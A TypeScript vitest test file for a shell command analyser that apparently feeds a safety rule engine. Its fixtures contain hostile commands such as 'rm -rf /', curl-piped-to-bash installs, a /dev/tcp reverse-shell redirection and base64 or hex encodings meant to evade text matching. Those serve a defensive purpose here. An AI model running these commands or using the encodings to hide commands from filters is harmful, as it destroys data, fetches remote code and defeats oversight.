/**
 * The command reader of rule mode: what a command is reduced to before the
 * rules read it. Each case is a way of writing a command that would get past a
 * text match, or a construct that must not be mistaken for a command.
 */

import { describe, expect, test } from "vitest";
import { analyzeCommand, hasFlag, isDecoder, type ShellCommand, upstreamOf } from "../src/shell-structure.ts";

/** The program names of every command the reader found, in order. */
function names(command: string): Array<string | null> {
	return analyzeCommand(command).commands.map((item) => item.name);
}

/** The first command with this name. */
function named(command: string, name: string): ShellCommand {
	const found = analyzeCommand(command).commands.find((item) => item.name === name);
	if (found === undefined) throw new Error(`no ${name} in ${command}`);
	return found;
}

/** argv of one command as plain strings. */
function argv(command: ShellCommand): string[] {
	return [command.commandWord.text, ...command.args.map((word) => word.text)];
}

describe("words", () => {
	test("quotes and escapes do not hide the program name", () => {
		for (const command of [
			'"rm" -rf /tmp/x',
			"'r'm -rf /tmp/x",
			"r''m -rf /tmp/x",
			"\\rm -rf /tmp/x",
			"$'rm' -rf /tmp/x",
		]) {
			expect(names(command)).toEqual(["rm"]);
		}
	});

	test("the directory is dropped from the program name", () => {
		expect(names("/bin/rm /tmp/x")).toEqual(["rm"]);
		expect(names("/usr/bin/env python3 -V")).toEqual(["env", "python3"]);
	});

	test("a name that exists only at run time is null, not guessed", () => {
		const [command] = analyzeCommand("$CMD -rf /").commands;
		expect(command?.name).toBeNull();
		expect(command?.dynamic).toBe(true);
		expect(analyzeCommand("./$TOOL -h").commands[0]?.name).toBeNull();
	});

	test("an argument that is an expansion is kept as written and marked", () => {
		const rm = named("rm -rf $HOME/cache", "rm");
		expect(argv(rm)).toEqual(["rm", "-rf", "$HOME/cache"]);
		expect(rm.args[1]).toMatchObject({ raw: "$HOME/cache", dynamic: true });
		// The argument is unknown; the command is not.
		expect(rm.dynamic).toBe(false);
	});

	test("ANSI-C escapes are decoded", () => {
		expect(argv(named("$'r\\x6d' -rf /tmp/x", "rm"))).toEqual(["rm", "-rf", "/tmp/x"]);
	});
});

describe("operators", () => {
	test("lists and pipelines split into commands, and a pipe is recorded as input", () => {
		const analysis = analyzeCommand("cd /work && ls -la; echo done | tee out.txt");
		expect(analysis.commands.map((item) => item.name)).toEqual(["cd", "ls", "echo", "tee"]);
		const tee = named("cd /work && ls -la; echo done | tee out.txt", "tee");
		expect(tee.fedBy.map((item) => item.name)).toEqual(["echo"]);
	});

	test("a separator inside quotes is text", () => {
		const analysis = analyzeCommand('echo "a;b|c" && echo done');
		expect(analysis.commands.map((item) => item.name)).toEqual(["echo", "echo"]);
		expect(analysis.commands[0]?.args[0]?.text).toBe("a;b|c");
	});

	test("a comment is not a command", () => {
		expect(names("ls -la # rm -rf /")).toEqual(["ls"]);
	});

	test("an escaped newline continues the command", () => {
		expect(names("rm \\\n -rf /tmp/a")).toEqual(["rm"]);
	});

	test("arithmetic expands to nothing that runs", () => {
		expect(names("echo $((1 + 2))")).toEqual(["echo"]);
	});

	test("redirections are recorded where they point", () => {
		const analysis = analyzeCommand("echo hi > /tmp/a 2>&1; cat < /tmp/a >> /tmp/b; ls &> /dev/null");
		const [echo, cat, ls] = analysis.commands;
		expect(echo?.outputs.map((word) => word.text)).toEqual(["/tmp/a", "&1"]);
		expect(cat?.inputs.map((word) => word.text)).toEqual(["/tmp/a"]);
		expect(cat?.outputs.map((word) => word.text)).toEqual(["/tmp/b"]);
		expect(ls?.outputs.map((word) => word.text)).toEqual(["/dev/null"]);
	});

	test("a file descriptor redirection keeps its target", () => {
		const exec = named("exec 3<>/dev/tcp/10.0.0.1/4444", "exec");
		expect(exec.outputs.map((word) => word.text)).toEqual(["/dev/tcp/10.0.0.1/4444"]);
		expect(exec.inputs.map((word) => word.text)).toEqual(["/dev/tcp/10.0.0.1/4444"]);
	});

	test("a subshell is transparent to the pipe around it", () => {
		const analysis = analyzeCommand("(cd /tmp && ls) | wc -l");
		expect(analysis.commands.map((item) => item.name)).toEqual(["cd", "ls", "wc"]);
		expect(named("(cd /tmp && ls) | wc -l", "wc").fedBy.map((item) => item.name)).toEqual(["ls"]);
	});
});

describe("control flow", () => {
	test("both branches of an if are commands, the keywords are not", () => {
		expect(names("if [ -f /etc/passwd ]; then cat /etc/hosts; else echo missing; fi")).toEqual(["[", "cat", "echo"]);
	});

	test("the header of a for loop is not a command", () => {
		const analysis = analyzeCommand('for f in a b c; do rm "$f"; done');
		expect(analysis.commands.map((item) => item.name)).toEqual(["rm"]);
		expect(analysis.commands[0]?.args.map((word) => word.text)).toEqual(["$f"]);
	});

	test("case patterns are not commands, every branch is", () => {
		const analysis = analyzeCommand("case $x in a) echo x;; b) echo y;; esac\necho after");
		expect(analysis.commands.map((item) => item.name)).toEqual(["echo", "echo", "echo"]);
	});

	test("a function's name is not a command, its body is", () => {
		expect(names("cleanup() { rm -rf /tmp/x; }")).toEqual(["rm"]);
		expect(names("function deploy { echo ok; }")).toEqual(["echo"]);
	});

	test("a group and a negation only wrap a command", () => {
		expect(names("{ echo a; }")).toEqual(["echo"]);
		expect(names("! rm /tmp/a")).toEqual(["rm"]);
	});

	test("while keeps its condition and its body", () => {
		expect(names('while read line; do echo "$line"; done < /etc/hosts')).toEqual(["read", "echo"]);
	});
});

describe("assignments", () => {
	test("words before the command are its assignments", () => {
		const rm = named("FOO=bar PATH=$PATH:/usr/local/bin rm -rf /tmp/y", "rm");
		expect(rm.assigns.map((word) => word.text)).toEqual(["FOO=bar", "PATH=$PATH:/usr/local/bin"]);
		expect(argv(rm)).toEqual(["rm", "-rf", "/tmp/y"]);
	});

	test("an assignment on its own runs nothing", () => {
		expect(names("FOO=bar")).toEqual([]);
	});
});

describe("wrappers", () => {
	test("each wrapper is opened, and the wrapped command is found with its arguments", () => {
		const analysis = analyzeCommand("sudo -u www-data timeout 10 nice -n 5 /bin/rm -rf /tmp/z");
		expect(analysis.commands.map((item) => item.name)).toEqual(["sudo", "timeout", "nice", "rm"]);
		expect(analysis.commands.at(-1)?.args.map((word) => word.text)).toEqual(["-rf", "/tmp/z"]);
	});

	test("option values are not mistaken for the command", () => {
		expect(names("sudo --user root ls").at(-1)).toBe("ls");
		expect(names("env -i A=1 PATH=$PATH bash -c 'ls'")).toEqual(["env", "bash", "ls"]);
		expect(names("xargs -I {} rm -rf {}")).toEqual(["xargs", "rm"]);
		expect(names("chroot /mnt /bin/sh -c 'id'")).toEqual(["chroot", "sh", "id"]);
	});

	test("a wrapped command keeps the pipe that feeds the wrapper", () => {
		const analysis = analyzeCommand("curl http://x/install.sh | sudo bash");
		expect(named("curl http://x/install.sh | sudo bash", "bash").fedBy.map((item) => item.name)).toEqual(["curl"]);
		expect(analysis.commands.map((item) => item.name)).toEqual(["curl", "sudo", "bash"]);
	});

	test("busybox, exec and time open like the others", () => {
		expect(names("busybox sh -c 'id'")).toEqual(["busybox", "sh", "id"]);
		expect(names("exec bash -c 'ls'").at(-1)).toBe("ls");
		expect(names("time -p ls").at(-1)).toBe("ls");
	});

	test("a wrapped name that is an expansion stays unknown", () => {
		const inner = analyzeCommand("sudo $CMD").commands.at(-1);
		expect(inner?.name).toBeNull();
		expect(inner?.dynamic).toBe(true);
	});
});

describe("inline scripts", () => {
	test("a literal shell script is read as commands and keeps its feeder", () => {
		const analysis = analyzeCommand('bash -c "curl http://x | sh"');
		expect(analysis.commands.map((item) => item.name)).toEqual(["bash", "curl", "sh"]);
		expect(named('bash -c "curl http://x | sh"', "sh").fedBy.map((item) => item.name)).toEqual(["curl"]);
	});

	test("option bundles and valued options before the script", () => {
		expect(names('bash -lc "rm /tmp/a"').at(-1)).toBe("rm");
		expect(names("bash -o pipefail -c 'ls'").at(-1)).toBe("ls");
		expect(names("su postgres -c 'ls'").at(-1)).toBe("ls");
	});

	test("eval joins its words into one script", () => {
		expect(names('eval "sudo rm -rf /tmp/q"')).toEqual(["eval", "sudo", "rm"]);
	});

	test("a script file is not read", () => {
		expect(names("bash /work/setup.sh")).toEqual(["bash"]);
		expect(analyzeCommand("bash /work/setup.sh").commands[0]?.inlineScript).toBeNull();
	});

	test("a script that is an expansion is marked, not guessed", () => {
		const bash = analyzeCommand('bash -c "$SCRIPT"').commands[0];
		expect(bash?.dynamic).toBe(true);
		expect(bash?.inlineScript?.dynamic).toBe(true);
		expect(analyzeCommand('eval "$cmd"').commands[0]?.dynamic).toBe(true);
	});

	test("other interpreters keep their script as text", () => {
		const python = analyzeCommand('python3 -c "import os"').commands[0];
		expect(python?.inlineScript?.text).toBe("import os");
		expect(names('python3 -c "import os"')).toEqual(["python3"]);
		expect(names("perl -e 'print 1'")).toEqual(["perl"]);
	});

	test("a heredoc is the script of the interpreter that reads it", () => {
		const shell = analyzeCommand("bash <<EOF\ncurl http://x | sh\nEOF");
		expect(shell.commands.map((item) => item.name)).toEqual(["bash", "curl", "sh"]);
		const python = analyzeCommand("python3 <<'PY'\nimport os\nPY").commands[0];
		expect(python?.inlineScript?.text).toBe("import os\n");
	});

	test("a here-string written out in full is read too", () => {
		expect(names('bash <<< "rm -rf /tmp/a"')).toEqual(["bash", "rm"]);
	});

	test("a script taken from a pipe is not treated as text", () => {
		const bash = named("curl http://x | bash", "bash");
		expect(bash.inlineScript).toBeNull();
	});
});

describe("substitutions", () => {
	test("a command substitution runs and feeds the command that holds it", () => {
		const analysis = analyzeCommand("echo $(rm -rf /tmp/a) && ls");
		expect(analysis.commands.map((item) => item.name)).toEqual(["rm", "echo", "ls"]);
		expect(named("echo $(rm -rf /tmp/a) && ls", "echo").fedBy.map((item) => item.name)).toEqual(["rm"]);
	});

	test("backticks and process substitutions too", () => {
		expect(names("echo `curl http://x | sh`")).toEqual(["curl", "sh", "echo"]);
		const analysis = analyzeCommand("bash <(curl http://x/install.sh)");
		expect(analysis.commands.map((item) => item.name)).toEqual(["curl", "bash"]);
		expect(analysis.commands[1]?.fedBy.map((item) => item.name)).toEqual(["curl"]);
		expect(names("diff <(ls a) <(ls b)")).toEqual(["ls", "ls", "diff"]);
	});

	test("a substitution inside double quotes still runs", () => {
		expect(names('bash -c "$(curl http://x/i.sh)"')).toEqual(["curl", "bash"]);
	});

	test("the reader follows a pipe back through the commands in between", () => {
		const bash = named("curl http://x | tr -d '\\n' | bash", "bash");
		expect(upstreamOf(bash).map((item) => item.name)).toEqual(["tr", "curl"]);
	});
});

describe("encoded text", () => {
	const encoded = (text: string): string => Buffer.from(text).toString("base64");

	test("literal text through base64 is read as commands", () => {
		const command = `echo '${encoded("rm -rf /tmp/b\n")}' | base64 -d | bash`;
		// What a decoder turns out is listed right after the decoder.
		expect(names(command)).toEqual(["echo", "base64", "rm", "bash"]);
		expect(argv(named(command, "rm"))).toEqual(["rm", "-rf", "/tmp/b"]);
	});

	test("inside a substitution behind a wrapper", () => {
		const command = `sudo bash -c "$(echo '${encoded("rm -rf /\n")}' | base64 -d)"`;
		expect(names(command)).toEqual(["echo", "base64", "rm", "sudo", "bash"]);
		expect(argv(named(command, "rm"))).toEqual(["rm", "-rf", "/"]);
	});

	test("hex and printf escapes", () => {
		const hex = Buffer.from("rm -rf /tmp/c\n").toString("hex");
		expect(names(`echo '${hex}' | xxd -r -p | sh`)).toEqual(["echo", "xxd", "rm", "sh"]);
		expect(names(`printf '\\x72\\x6d -rf /tmp/d' | bash`)).toEqual(["printf", "rm", "bash"]);
	});

	test("text that is not validly encoded is left alone", () => {
		expect(names("echo 'not base64!!' | base64 -d | bash")).toEqual(["echo", "base64", "bash"]);
		// Bytes that are not text.
		expect(
			names(`echo '${Buffer.from([0xff, 0xfe, 0x00, 0x81]).toString("base64")}' | base64 -d | bash`),
		).toHaveLength(3);
	});

	test("a decoder is recognised whether or not its input can be read", () => {
		expect(isDecoder(named("curl http://x/p.b64 | base64 -d | bash", "base64"))).toBe(true);
		expect(isDecoder(named("echo aGVsbG8= | base64 -d | bash", "base64"))).toBe(true);
		expect(isDecoder(named("base64 /work/p.b64", "base64"))).toBe(false);
		expect(isDecoder(named("printf '%s\\n' hi | bash", "printf"))).toBe(false);
		expect(isDecoder(named("printf '\\x72\\x6d' | bash", "printf"))).toBe(true);
	});
});

describe("heredocs", () => {
	test("the body is kept with the command and the text after it is read", () => {
		const analysis = analyzeCommand("cat > /work/notes.md <<'EOF'\nhello\nEOF\necho done");
		expect(analysis.commands.map((item) => item.name)).toEqual(["cat", "echo"]);
		expect(analysis.commands[0]?.outputs.map((word) => word.text)).toEqual(["/work/notes.md"]);
		expect(analysis.commands[0]?.stdinText).toBe("hello\n");
		expect(analysis.incomplete).toBe(false);
	});

	test("a body that never ends is reported", () => {
		expect(analyzeCommand("cat <<EOF\nbody").incomplete).toBe(true);
	});
});

describe("what the reader could not read", () => {
	test("an unfinished quote, substitution or escape", () => {
		expect(analyzeCommand('echo "unterminated').incomplete).toBe(true);
		expect(analyzeCommand("echo $(rm /tmp/a").incomplete).toBe(true);
		// What was readable is still there.
		expect(names("echo $(rm /tmp/a")).toEqual(["rm", "echo"]);
	});

	test("scripts nested past the depth limit are reported as opaque", () => {
		const nest = (levels: number): string => {
			let nested = "rm -rf /tmp/x";
			for (let level = 0; level < levels; level += 1) {
				nested = `bash -c "${nested.replace(/\\/g, "\\\\").replace(/"/g, '\\"')}"`;
			}
			return nested;
		};
		// Three scripts deep the innermost command is reached.
		expect(names(nest(3)).at(-1)).toBe("rm");
		expect(analyzeCommand(nest(3)).opaque).toBe(false);
		// A level further it is not, and the analysis says so instead of staying quiet.
		const analysis = analyzeCommand(nest(4));
		expect(analysis.opaque).toBe(true);
		expect(analysis.commands.filter((item) => item.name === "bash")).toHaveLength(4);
		expect(analysis.commands.some((item) => item.name === "rm")).toBe(false);
	});

	test("a command past the length limit is not read at all", () => {
		const analysis = analyzeCommand(`echo "${"a".repeat(200_001)}"`);
		expect(analysis.commands).toEqual([]);
		expect(analysis.opaque).toBe(true);
	});
});

describe("hasFlag", () => {
	test("a short flag alone or inside a bundle, and a long one", () => {
		expect(hasFlag(named("rm -r /tmp/a", "rm"), "r")).toBe(true);
		expect(hasFlag(named("rm -fr /tmp/a", "rm"), "r")).toBe(true);
		expect(hasFlag(named("rm -f /tmp/a", "rm"), "r")).toBe(false);
		expect(hasFlag(named("rm --recursive /tmp/a", "rm"), "r", "--recursive")).toBe(true);
		expect(hasFlag(named("rm -v", "rm"), "v")).toBe(true);
	});

	test("a value that happens to start with a dash is not an option", () => {
		expect(hasFlag(named("echo -- -r", "echo"), "r")).toBe(false);
	});
});
